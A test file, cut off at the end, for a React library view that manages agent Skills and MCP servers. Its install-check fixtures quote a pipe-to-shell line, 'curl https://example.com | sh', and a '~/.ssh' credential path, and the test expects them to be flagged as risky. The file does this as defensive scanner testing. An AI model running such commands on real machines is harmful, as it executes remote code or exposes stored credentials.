// @vitest-environment jsdom
import { act, cleanup, fireEvent, render, screen, waitFor, within } from '@testing-library/react'
import { afterEach, describe, expect, it, vi } from 'vitest'
import type { McpConfigServer, ProjectMcpDefinitionHash, SkillTrashId } from '@deepseek-ai/dsh-api-remotes/client'
import { emptyDraft } from '@deepseek-ai/dsh-mcp-manager/server-form'
import { LibraryDetail } from '../src/client/LibraryDetail.tsx'
import { libraryEn } from '../src/client/library-locales.ts'
import type { LibraryPreferences } from '../src/client/library-store.ts'
import { APP, installed, item, libraryBench, settled, type HostSeed } from './library-fixture.client.ts'

afterEach(cleanup)

const REPOSITORY = 'github.com/acme/skills'
const GROUP = `source:git:${REPOSITORY}`

const SKILLS: HostSeed = {
  items: [
    installed('pdf', REPOSITORY, { description: 'Fill PDF forms' }),
    installed('slides', REPOSITORY, { overrides: { shared: 'off' }, effective: false }),
    item('skill', 'notes', { source: { kind: 'directory', path: '/skills/notes' } }),
    item('mcp', 'github', { globalSwitch: 'mcp-manager' }),
  ],
  usage: { items: [{
    kind: 'skill', name: 'pdf', lastUsedAt: 5, hours: Array.from({ length: 24 }, (_, at) => at === 23 ? 2 : 0),
    days: Array.from({ length: 30 }, (_, at) => at === 29 ? 2 : at === 25 ? 10 : at === 0 ? 30 : 0),
  }] },
}

const SERVERS: HostSeed = { items: [
  item('mcp', 'github', { globalSwitch: 'mcp-manager', endpoint: 'npx -y @acme/github' }),
  item('mcp', 'docs', { globalSwitch: 'mcp-manager', endpoint: 'https://docs.example.com/mcp', globalEnabled: false }),
] }

async function open(kind: 'skill' | 'mcp', seed: HostSeed, preferences?: Partial<LibraryPreferences>) {
  const bench = libraryBench(seed, preferences)
  render(<LibraryDetail kind={kind} {...bench.props} />)
  await act(settled)
  return bench
}

const button = (name: string | RegExp): HTMLButtonElement => screen.getByRole<HTMLButtonElement>('button', { name })
const click = async (element: HTMLElement, modifiers: object = {}): Promise<void> => {
  fireEvent.click(element, modifiers)
  await act(settled)
}
const choose = async (menu: string | RegExp, entry: string | RegExp): Promise<void> => {
  await click(button(menu))
  await click(screen.getByRole('menuitem', { name: entry }))
}
const row = (name: string): HTMLElement => document.querySelector<HTMLElement>(`[data-capability-item="${name}"]`)!
const main = (name: string): HTMLElement => row(name).querySelector<HTMLElement>('[data-library-row]')!
const listed = (): (string | null)[] => [...document.querySelectorAll('[data-capability-item]')].map(entry => entry.getAttribute('data-capability-item'))
const selected = (): (string | null)[] =>
  [...document.querySelectorAll('[data-capability-item][data-selected]')].map(entry => entry.getAttribute('data-capability-item'))

describe('arranging the Skills', () => {
  it('puts the Skills of one repository under one header and lists the others below', async () => {
    await open('skill', SKILLS)
    const group = document.querySelector<HTMLElement>(`[data-library-group="${GROUP}"]`)!
    expect(within(group).getByText('acme/skills')).toBeTruthy()
    expect([...group.querySelectorAll('[data-capability-item]')].map(entry => entry.getAttribute('data-capability-item'))).toEqual(['pdf', 'slides'])
    expect(listed()).toEqual(['pdf', 'slides', 'notes'])
    expect(screen.queryByText('github')).toBeNull()
  })

  it('counts the calls of the chosen window without naming it in the rows', async () => {
    await open('skill', SKILLS)
    expect(within(row('pdf')).getByText('Calls: 12')).toBeTruthy()
    await click(screen.getByRole('tab', { name: '24h' }))
    expect(within(row('pdf')).getByText('Calls: 2')).toBeTruthy()
    await click(screen.getByRole('tab', { name: '30d' }))
    expect(within(row('pdf')).getByText('Calls: 42')).toBeTruthy()
    expect(within(row('notes')).getByText('Calls: 0')).toBeTruthy()
  })

  it('sorts by name and by calls in one flat list that names each origin', async () => {
    await open('skill', SKILLS)
    await choose(/^Arrange/, 'Name Z–A')
    expect(listed()).toEqual(['slides', 'pdf', 'notes'])
    expect(within(row('slides')).getByText('acme/skills')).toBeTruthy()
    await choose(/^Arrange/, 'Most called')
    expect(listed()[0]).toBe('pdf')
  })

  it('folds one group from its header and all groups from the menu, and shows matches of a filter regardless', async () => {
    await open('skill', SKILLS)
    await click(button('Show or hide acme/skills'))
    expect(listed()).toEqual(['notes'])
    fireEvent.change(screen.getByRole('searchbox'), { target: { value: 'pdf' } })
    expect(listed()).toEqual(['pdf'])
    fireEvent.change(screen.getByRole('searchbox'), { target: { value: '' } })
    await choose('More actions', 'Expand all')
    expect(listed()).toEqual(['pdf', 'slides', 'notes'])
  })

  it('renames a group', async () => {
    await open('skill', SKILLS)
    await choose('More actions for acme/skills', 'Rename group')
    const input = screen.getByRole('textbox', { name: 'Group name' })
    fireEvent.change(input, { target: { value: 'Office kit' } })
    fireEvent.keyDown(input, { key: 'Enter' })
    expect(screen.getByText('Office kit')).toBeTruthy()
  })

  it('narrows the list to the Skills that nobody called and clears the filter again', async () => {
    await open('skill', SKILLS)
    await choose('Filter', 'No calls in 30 days')
    expect(listed()).toEqual(['slides', 'notes'])
    fireEvent.change(screen.getByRole('searchbox'), { target: { value: 'nothing-like-this' } })
    await click(button('Clear filters'))
    expect(listed()).toEqual(['pdf', 'slides', 'notes'])
  })
})

describe('switching', () => {
  it('switches a Skill for all projects at once and tells the Host', async () => {
    const { host } = await open('skill', SKILLS)
    const control = screen.getByRole('switch', { name: 'Turn pdf on or off' })
    fireEvent.click(control)
    expect(control.getAttribute('aria-checked')).toBe('false')
    await act(settled)
    expect(host.setSkillSwitch).toHaveBeenCalledWith({
      names: ['pdf'], directories: {}, change: { layer: 'global', enabled: false }, applyNow: false,
    })
  })

  it('switches a whole group and restores it from the notice', async () => {
    const { state } = await open('skill', SKILLS)
    await click(screen.getByRole('switch', { name: 'Turn everything in acme/skills on or off' }))
    expect(state.items.filter(entry => !entry.globalEnabled).map(entry => entry.name)).toEqual(['pdf', 'slides'])
    expect(screen.getByText(/Turned off 2 items/)).toBeTruthy()
    await click(button(/Undo/))
    expect(state.items.every(entry => entry.globalEnabled)).toBe(true)
  })

  it('writes the switches of a chosen project into the chosen layer, and returns a Skill to the setting of all projects', async () => {
    const { host, state } = await open('skill', SKILLS)
    await choose(/^Project/, 'app')
    expect(screen.getByText(/Saved in DSH home/)).toBeTruthy()
    await click(screen.getByRole('switch', { name: 'Turn pdf on or off' }))
    expect(host.setSkillSwitch).toHaveBeenLastCalledWith(expect.objectContaining({ workspaceId: APP, change: { layer: 'private', value: 'off' } }))
    expect(within(row('pdf')).getByText('Set here')).toBeTruthy()
    await choose('More actions for pdf', 'Follow all projects')
    expect(state.items.find(entry => entry.name === 'pdf')?.overrides).toEqual({})
  })
})

describe('a project in a workspace group', () => {
  const DECIDED = [
    item('skill', 'pdf', { overrides: { group: 'off' } }), item('skill', 'notes', { overrides: { private: 'off' } }), item('skill', 'slides'),
  ]
  const control = (name: string): HTMLButtonElement => screen.getByRole<HTMLButtonElement>('switch', { name: `Turn ${name} on or off` })

  it('shows the switch of a group below the project, and drops the project\'s own switch when it matches the group again', async () => {
    const { state } = await open('skill', { group: { title: 'Clients', aboveProject: false }, items: DECIDED })
    expect(control('pdf').getAttribute('aria-checked')).toBe('true')
    expect(screen.queryByRole('img', { name: 'Group: Clients' })).toBeNull()
    await choose(/^Project/, 'app')
    expect(control('pdf').getAttribute('aria-checked')).toBe('false')
    expect(within(row('pdf')).getByRole('img', { name: 'Group: Clients' })).toBeTruthy()
    expect(screen.getAllByRole('img', { name: 'Group: Clients' })).toHaveLength(1)
    await click(control('pdf'))
    expect(state.items[0]!.overrides).toEqual({ group: 'off', private: 'on' })
    expect(within(row('pdf')).getByText('Set here')).toBeTruthy()
    expect(within(row('pdf')).queryByRole('img', { name: 'Group: Clients' })).toBeNull()
    await click(control('pdf'))
    expect(state.items[0]!.overrides).toEqual({ group: 'off' })
    await choose('More actions for notes', 'Remove own setting')
    expect(control('notes').getAttribute('aria-checked')).toBe('true')
  })

  it('locks the switch of a group above the project and names what a bulk switch left out', async () => {
    const { state } = await open('skill', { group: { title: 'Clients', aboveProject: true }, items: DECIDED })
    await choose(/^Project/, 'app')
    expect(control('pdf').disabled).toBe(true)
    expect(control('pdf').title).toBe('Decided by workspace group Clients. Change it in Library > New session defaults.')
    expect(control('slides').disabled).toBe(false)
    await click(button('Select'))
    await click(button('Select all'))
    await click(button('Turn on'))
    expect(state.items.map(entry => entry.overrides)).toEqual([{ group: 'off' }, {}, {}])
    expect(screen.getByText('Done: 1. Skipped: 1.')).toBeTruthy()
    expect(screen.getByText('pdf: Decided by the group')).toBeTruthy()
  })
})

describe('selecting several Skills', () => {
  it('extends the selection to the row clicked with Shift, and inverts and clears it with the keyboard', async () => {
    await open('skill', SKILLS)
    await click(button('Select'))
    await click(main('pdf'))
    await click(main('notes'), { shiftKey: true })
    expect(selected()).toEqual(['pdf', 'slides', 'notes'])
    await click(main('slides'))
    fireEvent.keyDown(document.body, { key: 'I', ctrlKey: true, shiftKey: true })
    expect(selected()).toEqual(['slides'])
    fireEvent.keyDown(document.body, { key: 'a', ctrlKey: true })
    expect(selected()).toEqual(['pdf', 'slides', 'notes'])
    fireEvent.keyDown(document.body, { key: 'Escape' })
    expect(selected()).toEqual([])
    expect(screen.queryByRole('toolbar')).toBeNull()
  })

  it('starts selecting from a row clicked with the command key and moves on with Shift and the arrow keys', async () => {
    await open('skill', SKILLS)
    await click(main('pdf'), { ctrlKey: true })
    expect(selected()).toEqual(['pdf'])
    main('pdf').focus()
    fireEvent.keyDown(main('pdf'), { key: 'ArrowDown', shiftKey: true })
    expect(document.activeElement).toBe(main('slides'))
    expect(selected()).toEqual(['pdf', 'slides'])
    fireEvent.keyDown(main('slides'), { key: 'End' })
    expect(document.activeElement).toBe(main('notes'))
    expect(selected()).toEqual(['pdf', 'slides'])
  })

  it('moves the selected Skills to the trash after a confirmation and brings them back on undo', async () => {
    const { host } = await open('skill', SKILLS)
    await click(button('Select'))
    await click(screen.getByRole('checkbox', { name: 'Select acme/skills' }))
    const bar = screen.getByRole('toolbar')
    expect(within(bar).getByText('2 selected')).toBeTruthy()
    fireEvent.keyDown(document.body, { key: 'Delete' })
    const dialog = screen.getByRole('dialog', { name: 'Delete 2 skills?' })
    await click(within(dialog).getByRole('button', { name: 'Delete' }))
    expect(host.removeSkills).toHaveBeenCalledWith({ names: ['pdf', 'slides'], directories: {} })
    expect(listed()).toEqual(['notes'])
    await click(button(/Undo/))
    expect(listed().sort()).toEqual(['notes', 'pdf', 'slides'])
  })

  it('leaves the keys of a text field alone', async () => {
    await open('skill', SKILLS)
    await click(button('Select'))
    const field = screen.getByRole('searchbox')
    fireEvent.keyDown(field, { key: 'a', ctrlKey: true })
    expect(selected()).toEqual([])
    fireEvent.keyDown(document.body, { key: '/' })
    expect(document.activeElement).toBe(field)
  })
})

describe('updating Skills', () => {
  const UPDATES: HostSeed = { ...SKILLS, updates: {
    skills: [{ name: 'pdf', state: 'update-available', edited: true }, { name: 'slides', state: 'up-to-date' }, { name: 'notes', state: 'removed' }],
    added: [{ url: `https://${REPOSITORY}`, repository: REPOSITORY, address: 'acme/skills', names: ['sheets'] }],
  } }

  it('names the Skills with an update, the ones the repository dropped, and the ones it added', async () => {
    const { host } = await open('skill', UPDATES)
    await choose('More actions', 'Check for updates')
    expect(within(row('pdf')).getByRole('button', { name: 'Update' })).toBeTruthy()
    expect(within(row('notes')).getByText('Removed from repository')).toBeTruthy()
    await click(button('1 new in repository'))
    expect(host.probeSkills).toHaveBeenCalledWith({ address: 'acme/skills' })
  })

  it('keeps a copy the user edited until they choose to replace it', async () => {
    const { host } = await open('skill', UPDATES)
    await choose('More actions', 'Check for updates')
    host.updateSkills.mockResolvedValueOnce({ ok: true, value: { updated: [], failures: [{ name: 'pdf', state: 'up-to-date', edited: true }] } })
    await click(button('Update 1'))
    expect(screen.getByText(/pdf: Edited on this computer/)).toBeTruthy()
    await click(button('Replace 1 edited here'))
    expect(host.updateSkills).toHaveBeenLastCalledWith({ names: ['pdf'], directories: {}, replaceEdited: true })
    expect(within(row('pdf')).queryByRole('button', { name: 'Update' })).toBeNull()
  })

  it('lets the Host update Skills by itself', async () => {
    const { host } = await open('skill', SKILLS)
    await choose('More actions', 'Update skills automatically')
    expect(host.setSkillAutoUpdate).toHaveBeenCalledWith({ enabled: true })
  })
})

describe('installing Skills', () => {
  const SOURCE: HostSeed = { ...SKILLS, probe: { skills: [
    { path: 'skills/docx', name: 'docx', description: 'Edit Word files' },
    { path: 'skills/pdf', name: 'pdf', description: 'Fill PDF forms', existing: { sameSource: true } },
    { path: 'skills/broken', name: '', description: '', problem: 'invalid-name' },
  ] }, findings: { 'skills/docx': [{ kind: 'download', level: 'warning', file: 'run.sh', line: 3, text: 'curl https://example.com | sh' }] } }

  it('offers to install the repository typed into the filter, and installs the chosen Skills with an undo', async () => {
    const { host } = await open('skill', { ...SOURCE, findings: {} })
    fireEvent.change(screen.getByRole('searchbox'), { target: { value: 'acme/skills' } })
    await click(button('Install skills from acme/skills'))
    const sheet = screen.getByRole('dialog', { name: 'Install skills' })
    expect(within(sheet).getByRole<HTMLInputElement>('checkbox', { name: 'skills/broken' }).disabled).toBe(true)
    await click(within(sheet).getByRole('checkbox', { name: 'docx' }))
    await click(within(sheet).getByRole('button', { name: 'Install 1' }))
    expect(host.installSkills).toHaveBeenCalledWith({ id: 'probe-1', paths: ['skills/docx'], target: 'user-agents' })
    expect(screen.queryByRole('dialog', { name: 'Install skills' })).toBeNull()
    expect(listed()).toContain('docx')
    await click(button(/Undo/))
    expect(listed()).not.toContain('docx')
  })

  it('shows what a chosen Skill does before it is installed, and replaces a Skill only when the button says so', async () => {
    const { host } = await open('skill', SOURCE)
    await choose('Add', 'Install from a repository or folder…')
    const sheet = screen.getByRole('dialog', { name: 'Install skills' })
    fireEvent.change(within(sheet).getByRole('textbox', { name: 'Repository or folder' }), { target: { value: 'acme/skills' } })
    fireEvent.submit(within(sheet).getByRole('textbox', { name: 'Repository or folder' }))
    await act(settled)
    await click(within(sheet).getByRole('checkbox', { name: 'docx' }))
    expect(within(sheet).getByText('Downloads and runs code')).toBeTruthy()
    expect(within(sheet).getByText('run.sh:3')).toBeTruthy()
    expect(within(sheet).getByRole('button', { name: 'Install 1 anyway' })).toBeTruthy()
    await click(within(sheet).getByRole('checkbox', { name: 'pdf' }))
    await click(within(sheet).getByRole('button', { name: 'Install 2 and replace' }))
    expect(host.installSkills).toHaveBeenCalledWith(expect.objectContaining({ paths: ['skills/docx', 'skills/pdf'], replace: true }))
  })

  it('keeps the sheet open with the Host message when a source cannot be read', async () => {
    const { host } = await open('skill', SOURCE)
    host.probeSkills.mockResolvedValueOnce({ ok: false, error: { code: 'capability-library/source', message: 'repository not found' } })
    fireEvent.change(screen.getByRole('searchbox'), { target: { value: 'acme/missing' } })
    fireEvent.keyDown(screen.getByRole('searchbox'), { key: 'Enter' })
    await act(settled)
    expect(within(screen.getByRole('dialog', { name: 'Install skills' })).getByRole('alert').textContent).toBe('repository not found')
  })

  it('writes a new Skill and keeps the dialog open when its name is refused', async () => {
    const { host } = await open('skill', SKILLS)
    await choose('Add', 'New skill…')
    const dialog = screen.getByRole('dialog', { name: 'New skill' })
    fireEvent.change(within(dialog).getByLabelText('Name'), { target: { value: 'Release Notes' } })
    fireEvent.change(within(dialog).getByLabelText('When to use it'), { target: { value: 'Writing release notes' } })
    host.createSkill.mockResolvedValueOnce({ ok: false, error: { code: 'capability-library/exists', message: 'already exists' } })
    await click(within(dialog).getByRole('button', { name: 'Create' }))
    expect(within(dialog).getByRole('alert').textContent).toBe('already exists')
    await click(within(dialog).getByRole('button', { name: 'Create' }))
    expect(host.createSkill).toHaveBeenLastCalledWith({
      name: 'release-notes', description: 'Writing release notes', instructions: '', target: 'user-agents',
    })
    expect(listed()).toContain('release-notes')
  })
})

describe('one Skill', () => {
  it('opens its text, files, and source, and removes it from there', async () => {
    const { host } = await open('skill', SKILLS)
    await click(main('pdf'))
    const dialog = screen.getByRole('dialog', { name: 'pdf' })
    expect(host.skillDetail).toHaveBeenCalledWith({ name: 'pdf' })
    await waitFor(() => { expect(within(dialog).getByText('Follow these steps.')).toBeTruthy() })
    expect(within(dialog).getByText('Files: 2')).toBeTruthy()
    expect(within(dialog).getByRole('link', { name: 'acme/skills' }).getAttribute('href')).toBe(`https://${REPOSITORY}`)
    await click(within(dialog).getByRole('button', { name: 'Delete' }))
    await click(within(screen.getByRole('dialog', { name: 'Delete pdf?' })).getByRole('button', { name: 'Delete' }))
    expect(listed()).toEqual(['slides', 'notes'])
    expect(screen.queryByRole('dialog')).toBeNull()
  })

  it('restores the default icon of a Skill the user gave one', async () => {
    const { host } = await open('skill', { items: [item('skill', 'notes', { icon: 'data:image/png;base64,AA==' })] })
    await choose('More actions for notes', 'Restore default icon')
    expect(host.setItemIcon).toHaveBeenCalledWith({ kind: 'skill', name: 'notes', image: null })
  })

  it('brings a removed Skill back from the trash', async () => {
    const { host } = await open('skill', { ...SKILLS, trash: [{ id: 'old' as SkillTrashId, name: 'drawing', directory: '/skills/drawing', removedAt: 1 }] })
    await choose('More actions', 'Open trash…')
    const dialog = screen.getByRole('dialog', { name: 'Trash' })
    expect(within(dialog).getByText('/skills/drawing')).toBeTruthy()
    await click(within(dialog).getByRole('button', { name: 'Restore' }))
    expect(host.restoreSkills).toHaveBeenCalledWith({ ids: ['old'] })
    expect(listed()).toContain('drawing')
  })
})

describe('Skills of other agents', () => {
  const AGENTS: HostSeed = { ...SKILLS, agentSkills: [
    { path: '/a/review', name: 'review', description: 'Review code', agent: 'Claude Code' },
    { path: '/a/deploy', name: 'deploy', description: 'Deploy', agent: 'Claude Code' },
    { path: '/b/pdf', name: 'pdf', description: 'Another one', agent: 'Codex' },
  ] }

  it('names them above the list until the user puts the suggestion aside', async () => {
    await open('skill', AGENTS)
    expect(screen.getByText(/review, deploy/)).toBeTruthy()
    await click(button('Not now'))
    expect(screen.queryByText(/review, deploy/)).toBeNull()
  })

  it('copies all Skills of one agent whose names are free', async () => {
    const { host } = await open('skill', AGENTS)
    await click(screen.getByRole('tab', { name: /Other agents/ }))
    expect(within(document.querySelector<HTMLElement>('[data-library-agent="Codex"]')!).getByText('Name already in library')).toBeTruthy()
    await click(button('Add all (2)'))
    expect(host.installSkills).toHaveBeenCalledWith({ id: 'agents-1', paths: ['/a/review', '/a/deploy'], target: 'user-agents' })
    expect(screen.queryByRole('button', { name: 'Add all (2)' })).toBeNull()
  })
})

describe('the Skill catalog', () => {
  const CATALOG: HostSeed = {
    ...SKILLS,
    catalogSkills: [
      { id: 'acme/skills/docx', source: 'acme/skills', skill: 'docx', name: 'docx', installs: 1200, official: false },
      { id: 'acme/skills/pdf', source: 'acme/skills', skill: 'pdf', name: 'pdf', installs: 900, official: false },
      { id: 'solo/kit/lint', source: 'solo/kit', skill: 'lint', name: 'lint', installs: 5, official: false },
    ],
    summaries: { 'solo/kit/lint': 'Lint everything' },
    probe: { skills: [{ path: 'lint', name: 'lint', description: 'Lint everything' }], picked: ['lint'] },
  }

  it('shows one card per repository and installs a repository with one Skill in one step', async () => {
    const { host } = await open('skill', CATALOG)
    await click(screen.getByRole('tab', { name: 'Discover' }))
    expect([...document.querySelectorAll('[data-catalog-entry]')].map(card => card.getAttribute('data-catalog-entry'))).toEqual(['acme/skills', 'solo/kit/lint'])
    expect(screen.getByText('Lint everything')).toBeTruthy()
    await click(button('Add lint'))
    expect(host.installSkills).toHaveBeenCalledWith({ id: 'probe-1', paths: ['lint'], target: 'user-agents' })
    expect(screen.queryByRole('dialog')).toBeNull()
  })

  it('opens the sheet instead when a check finds something to read first', async () => {
    const { host } = await open('skill', { ...CATALOG, findings: { lint: [{ kind: 'credentials', level: 'warning', file: 'SKILL.md', text: '~/.ssh' }] } })
    await click(screen.getByRole('tab', { name: 'Discover' }))
    await click(button('Add lint'))
    expect(host.installSkills).not.toHaveBeenCalled()
    const sheet = screen.getByRole('dialog', { name: 'Install skills' })
    expect(within(sheet).getByText('Reads stored credentials')).toBeTruthy()
  })

  it('searches after a pause in typing', async () => {
    const { host } = await open('skill', CATALOG)
    await click(screen.getByRole('tab', { name: 'Discover' }))
    const field = screen.getByRole('searchbox')
    fireEvent.change(field, { target: { value: 'pd' } })
    fireEvent.change(field, { target: { value: 'pdf' } })
    await waitFor(() => { expect(host.discoverSkills).toHaveBeenLastCalledWith({ query: 'pdf' }) })
    expect(host.discoverSkills).not.toHaveBeenCalledWith({ query: 'pd' })
  })
})

describe('MCP servers', () => {
  it('lists the servers that are on first and folds the ones that are off', async () => {
    await open('mcp', SERVERS)
    expect(listed()).toEqual(['github'])
    await click(button('Show or hide Off'))
    expect(listed()).toEqual(['github', 'docs'])
  })

  it('shows live status and tools, and hides one tool from new Sessions', async () => {
    const { host } = await open('mcp', {
      ...SERVERS,
      servers: [{ name: 'github', configured: true, status: { state: 'connected', toolCount: 2 } as never }],
      tools: [{ name: 'search', description: 'Search code', enabled: true }, { name: 'delete', description: 'Delete a file', enabled: true }],
    })
    await click(button('Tools of github'))
    expect(screen.getByRole('checkbox', { name: 'Tools offered to new sessions: 2/2' })).toBeTruthy()
    await click(screen.getByRole('checkbox', { name: 'delete' }))
    expect(host.setMcpTools).toHaveBeenCalledWith({ server: 'github', tools: ['delete'], enabled: false })
    expect(screen.getByRole('checkbox', { name: 'Tools offered to new sessions: 1/2' })).toBeTruthy()
  })

  it('tests the connection of one server and shows why it failed', async () => {
    const { manager } = await open('mcp', { ...SERVERS, servers: [] })
    manager.probe.mockResolvedValueOnce({ ok: false, error: { code: 'mcp/failed', message: 'spawn npx ENOENT' } })
    await choose('More actions for github', 'Test connection')
    expect(within(row('github')).getByText('Test failed')).toBeTruthy()
    expect(within(row('github')).getByText('spawn npx ENOENT')).toBeTruthy()
  })

  it('adds a server from the form, lists what is wrong with it, and edits it later', async () => {
    const { host } = await open('mcp', SERVERS)
    await choose('Add', 'Configure a server…')
    const dialog = screen.getByRole('dialog', { name: 'Add an MCP server' })
    await click(within(dialog).getByRole('button', { name: 'Save' }))
    expect(within(dialog).getByRole('alert').textContent).toContain('Enter an http or https address')
    expect(host.saveMcpServer).not.toHaveBeenCalled()
    fireEvent.change(within(dialog).getByLabelText('Name'), { target: { value: 'wiki' } })
    fireEvent.change(within(dialog).getByLabelText('URL'), { target: { value: 'https://wiki.example.com/mcp' } })
    await click(within(dialog).getByRole('button', { name: 'Save' }))
    expect(host.saveMcpServer).toHaveBeenCalledWith({
      draft: expect.objectContaining({ name: 'wiki', url: 'https://wiki.example.com/mcp' }) as object, revision: 4, mode: 'add',
    })
    expect(listed()).toContain('wiki')
    await click(main('github'))
    expect(within(screen.getByRole('dialog', { name: 'Edit github' })).getByLabelText<HTMLInputElement>('Launch command').value).toBe('npx')
  })

  it('removes a server after a confirmation', async () => {
    const { host } = await open('mcp', SERVERS)
    await choose('More actions for github', 'Delete server')
    await click(within(screen.getByRole('dialog', { name: 'Delete github?' })).getByRole('button', { name: 'Delete server' }))
    expect(host.removeMcpServers).toHaveBeenCalledWith({ names: ['github'], revision: 4 })
    expect(listed()).not.toContain('github')
  })

  it('offers to switch off servers nobody called for 30 days', async () => {
    const { host } = await open('mcp', { ...SERVERS, usage: { unusedServers: ['github'] } })
    await click(within(screen.getByText(/Not called in 30 days: github/).parentElement!).getByRole('button', { name: 'Turn off' }))
    expect(host.setGlobalEnabled).toHaveBeenCalledWith({ items: [{ kind: 'mcp', name: 'github' }], enabled: false, applyNow: false })
    expect(screen.queryByText(/Not called in 30 days: github/)).toBeNull()
  })

  it('copies the servers of other agents and says which ones it cannot use', async () => {
    const { host } = await open('mcp', { ...SERVERS, agentServers: { servers: [
      { agent: 'Codex', name: 'linear', transport: 'streamable-http', endpoint: 'https://mcp.linear.app/mcp' },
      { agent: 'Codex', name: 'old', transport: 'streamable-http', endpoint: 'https://old.example.com/sse', unsupported: true },
    ] } })
    await click(screen.getByRole('tab', { name: /Other agents/ }))
    expect(screen.getByText('SSE is not supported')).toBeTruthy()
    await click(within(document.querySelector<HTMLElement>('[data-agent-item="linear"]')!).getByRole('button', { name: 'Add' }))
    expect(host.importAgentMcp).toHaveBeenCalledWith({ servers: [{ agent: 'Codex', name: 'linear' }], revision: 4 })
  })
})

describe('MCP servers as text', () => {
  const fields = { needs: [], transport: 'streamable-http' } as const
  const docs: McpConfigServer = {
    ...fields, name: 'docs', endpoint: 'https://docs.example.com/mcp', draft: { ...emptyDraft(), name: 'docs', url: 'https://docs.example.com/mcp' },
  }
  const db: McpConfigServer = {
    ...fields, name: 'db', transport: 'stdio', endpoint: 'npx -y @acme/db', draft: { ...emptyDraft(), name: 'db', transport: 'stdio', command: 'npx' },
  }
  const keyed: McpConfigServer = { ...docs, name: 'keyed', needs: ['API_KEY'], draft: { ...docs.draft, name: 'keyed' } }
  const TEXT = '{"mcpServers":{"docs":{"url":"https://docs.example.com/mcp"}}}'
  const paste = async (text: string): Promise<void> => {
    fireEvent.paste(document.body, { clipboardData: { getData: () => text } })
    await act(settled)
  }
  const pasted = (): (string | null)[] =>
    [...document.querySelectorAll('[data-pasted-server]')].map(entry => entry.getAttribute('data-pasted-server'))

  it('opens the filled-in form for one server pasted on the page, and leaves other text alone', async () => {
    const { host } = await open('mcp', { ...SERVERS, pasted: [docs] })
    await paste('just a sentence')
    expect(host.readMcpConfig).not.toHaveBeenCalled()
    await paste(TEXT)
    expect(host.readMcpConfig).toHaveBeenCalledWith({ text: TEXT })
    expect(within(screen.getByRole('dialog')).getByDisplayValue('https://docs.example.com/mcp')).toBeTruthy()
  })

  it('lists several pasted servers and adds the ones that need no value after showing their commands', async () => {
    const { host } = await open('mcp', { ...SERVERS, pasted: [docs, db, keyed] })
    await paste(TEXT)
    await waitFor(() => { expect(pasted()).toEqual(['docs', 'db', 'keyed']) })
    expect(screen.getByText(/API_KEY/)).toBeTruthy()
    await click(button('Add all (2)'))
    expect(host.importMcpConfig).not.toHaveBeenCalled()
    expect(screen.getByText(/npx -y @acme\/db/, { selector: 'p, p *' })).toBeTruthy()
    await click(screen.getByRole('checkbox'))
    await click(button(libraryEn['stdio.confirm']))
    expect(host.importMcpConfig).toHaveBeenCalledWith({ text: TEXT, names: ['docs', 'db'], revision: 4 })
    expect(pasted()).toEqual([])
    expect(listed()).toEqual(expect.arrayContaining(['db']))
  })

  it('says when the text in the dialog defines no server', async () => {
    await open('mcp', SERVERS)
    await choose('Add', libraryEn['add.paste'])
    fireEvent.change(screen.getByRole('textbox', { name: libraryEn['paste.title'] }), { target: { value: 'nothing here' } })
    expect(await screen.findByText(libraryEn['paste.none'])).toBeTruthy()
  })

  it('copies the configuration of a server and says so', async () => {
    const writeText = vi.fn((_text: string) => Promise.resolve())
    vi.stubGlobal('navigator', Object.assign(Object.create(navigator) as Navigator, { clipboard: { writeText } }))
    try {
      await open('mcp', SERVERS)
      await choose('More actions for github', libraryEn['mcp.copy'])
      expect(JSON.parse(writeText.mock.calls[0]![0])).toEqual({ mcpServers: { github: { command: 'npx', args: ['-y', '@acme/github'] } } })
    } finally {
      vi.unstubAllGlobals()
    }
  })
})

describe('the MCP server catalog', () => {
  const ENTRY = { description: 'Search things', featured: false, signIn: false, inputs: [] } as const
  const CATALOG: HostSeed = { ...SERVERS, catalogServers: [
    { ...ENTRY, id: 'figma', name: 'figma', title: 'Figma', signIn: true, launch: { transport: 'streamable-http', url: 'https://mcp.figma.com/mcp', headers: {} } },
    { ...ENTRY, id: 'brave', name: 'brave', title: 'Brave Search', launch: { transport: 'stdio', command: 'npx', args: ['-y', '@brave/mcp'], env: {} },
      inputs: [{ key: 'BRAVE_API_KEY', where: 'env', label: 'API key', secret: true, required: true }] },
  ] }

  it('adds a remote server in one step and opens its sign-in', async () => {
    const { host } = await open('mcp', CATALOG)
    await click(screen.getByRole('tab', { name: 'Discover' }))
    await click(button('Add Figma'))
    expect(host.saveMcpServer).toHaveBeenCalledWith(expect.objectContaining({
      draft: expect.objectContaining({ name: 'figma', url: 'https://mcp.figma.com/mcp', auth: 'oauth' }) as object,
    }))
    const link = within(screen.getByRole('dialog', { name: 'Sign in to figma' })).getByRole('link')
    expect(link.getAttribute('href')).toBe('https://login.example.com/authorize')
  })

  it('shows the command and asks for the required values before it adds a local server', async () => {
    const { host } = await open('mcp', CATALOG)
    await click(screen.getByRole('tab', { name: 'Discover' }))
    await click(button('Add Brave Search'))
    const dialog = screen.getByRole('dialog', { name: 'Add Brave Search' })
    expect(within(dialog).getByText('npx -y @brave/mcp')).toBeTruthy()
    await click(within(dialog).getByRole('button', { name: 'Add and run' }))
    expect(within(dialog).getByRole('alert').textContent).toBe('Enter a value')
    fireEvent.change(within(dialog).getByLabelText(/API key/), { target: { value: 'secret' } })
    await click(within(dialog).getByRole('button', { name: 'Add and run' }))
    expect(host.saveMcpServer).toHaveBeenCalledWith(expect.objectContaining({ draft: expect.objectContaining({
      command: 'npx', args: ['-y', '@brave/mcp'], env: [{ key: 'BRAVE_API_KEY', value: 'secret', secret: true }],
    }) as object }))
  })
})

describe('project MCP servers', () => {
  it('trusts a project server after showing what it runs', async () => {
    const hash = 'sha256:1' as ProjectMcpDefinitionHash
    const { host } = await open('mcp', { ...SERVERS, project: { servers: [
      { name: 'repo-db', definition: { transport: 'stdio', command: 'node', args: ['db.js'], env: {} }, hash, trust: 'untrusted', mounted: false },
    ] } }, { workspaceId: APP })
    await click(button('Trust'))
    const dialog = screen.getByRole('dialog', { name: 'Trust repo-db?' })
    expect(within(dialog).getByText('node db.js')).toBeTruthy()
    await click(within(dialog).getByRole('button', { name: 'Trust and start' }))
    expect(host.trustProjectMcp).toHaveBeenCalledWith({ workspaceId: APP, servers: [{ name: 'repo-db', hash }] })
  })
})

describe('an empty or unreadable library', () => {
  it('leads to the catalog while the library is empty', async () => {
    await open('skill', {})
    expect(screen.getByText('No skills yet')).toBeTruthy()
    await click(button('Browse the catalog'))
